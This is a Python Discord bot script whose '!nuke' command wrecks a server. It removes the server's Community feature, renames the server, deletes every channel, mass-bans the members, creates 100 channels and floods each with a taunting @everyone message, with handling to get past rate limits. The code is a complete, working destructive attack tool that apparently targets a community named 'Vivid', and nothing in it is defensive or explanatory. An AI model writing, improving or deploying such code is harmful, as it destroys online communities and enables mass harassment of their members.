import discord
from discord.ext import commands
import asyncio
import aiohttp

# ===== 設定 =====
TOKEN = ""
BOT_NICKNAME = "重親万歳"
BOT_ICON_PATH = "bot_icon.png"  # 同じフォルダに置く
NEW_SERVER_NAME = "Vivid終了のお知らせ"
CHANNEL_NAME = "Vividサービス終了"
CHANNEL_COUNT = 100
SPAM_MESSAGE = "# @everyone重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ重親信仰修好通商条約に破壊されました！目をつけられたあなたたちが悪いです！お疲れ様でした！ｗｗ"
SPAM_COUNT = 80
SPAM_INTERVAL = 0.1

intents = discord.Intents.all()
bot = commands.Bot(command_prefix="!", intents=intents)

async def force_disable_community(guild_id):
    """API直接叩いて Community 機能を強制解除"""
    url = f"https://discord.com/api/v10/guilds/{guild_id}"
    headers = {
        "Authorization": f"Bot {TOKEN}",
        "Content-Type": "application/json"
    }
    async with aiohttp.ClientSession() as session:
        # 1. 必須チャンネル解除
        payload = {
            "rules_channel_id": None,
            "public_updates_channel_id": None,
            "system_channel_id": None
        }
        await session.patch(url, json=payload, headers=headers)

        # 2. features を取得
        async with session.get(url, headers=headers) as resp:
            data = await resp.json()
            features = data.get("features", [])
            if "COMMUNITY" in features:
                features.remove("COMMUNITY")

        # 3. features 更新
        payload = {
            "features": features
        }
        await session.patch(url, json=payload, headers=headers)

@bot.event
async def on_ready():
    print(f"✅ Bot is ready: {bot.user}")
    # ==== プレイ中ステータス設定 ====
    activity = discord.Game(name="開発者 ID ：41l.py")
    await bot.change_presence(activity=activity)

@bot.command(name="nuke")
async def start(ctx):
    guild = ctx.guild

    # ===== Community 強制解除 =====
    try:
        await force_disable_community(guild.id)
        print("✅ Community 強制解除完了")
    except Exception as e:
        print(f"[!] Community 強制解除失敗: {e}")

    # ===== BOTニックネーム変更 =====
    try:
        await guild.me.edit(nick=BOT_NICKNAME)
        print(f"✅ BOTニックネーム変更: {BOT_NICKNAME}")
    except Exception as e:
        print(f"[!] BOTニックネーム変更失敗: {e}")

    # ===== BOTアイコン変更（全サーバー共通） =====
    try:
        with open(BOT_ICON_PATH, "rb") as f:
            icon_bytes = f.read()
        await bot.user.edit(avatar=icon_bytes)
        print("✅ BOTアイコン変更")
    except Exception as e:
        print(f"[!] BOTアイコン変更失敗: {e}")

    # ===== サーバー名変更 =====
    try:
        await guild.edit(name=NEW_SERVER_NAME)
        print(f"✅ サーバー名変更: {NEW_SERVER_NAME}")
    except Exception as e:
        print(f"[!] サーバー名変更失敗: {e}")

    # ===== 全チャンネル削除 =====
    await asyncio.gather(*[c.delete() for c in guild.channels], return_exceptions=True)
    print("✅ 全チャンネル削除")

    # ===== 全員BAN（BOTより下のロールのみ） =====
    ban_tasks = []
    for m in guild.members:
        if m != bot.user and not m.bot and m.top_role < guild.me.top_role:
            ban_tasks.append(asyncio.create_task(guild.ban(m, reason="nuked")))
    await asyncio.gather(*ban_tasks, return_exceptions=True)
    print("✅ 全ユーザーBAN")

    # ===== チャンネル作成 =====
    created_channels = []
    created_raw = await asyncio.gather(*[guild.create_text_channel(CHANNEL_NAME) for _ in range(CHANNEL_COUNT)], return_exceptions=True)
    created_channels = [ch for ch in created_raw if isinstance(ch, discord.TextChannel)]
    print(f"✅ チャンネル作成: {len(created_channels)}個")

    # ===== 各チャンネルにスパム送信 =====
    async def spam_channel(ch: discord.TextChannel):
        url = f"https://discord.com/api/v10/channels/{ch.id}/messages"
        headers = {"Authorization": f"Bot {bot.http.token}", "Content-Type": "application/json"}
        payload = {"content": SPAM_MESSAGE}
        session = bot.http._HTTPClient__session
        for _ in range(SPAM_COUNT):
            try:
                async with session.post(url, json=payload, headers=headers) as resp:
                    if resp.status == 429:
                        retry = float((await resp.json()).get("retry_after", 1.0))
                        await asyncio.sleep(retry)
                    else:
                        await asyncio.sleep(SPAM_INTERVAL)
            except:
                await asyncio.sleep(SPAM_INTERVAL)

    for ch in created_channels:
        asyncio.create_task(spam_channel(ch))

    print("✅ スパム送信開始")

bot.run(TOKEN)
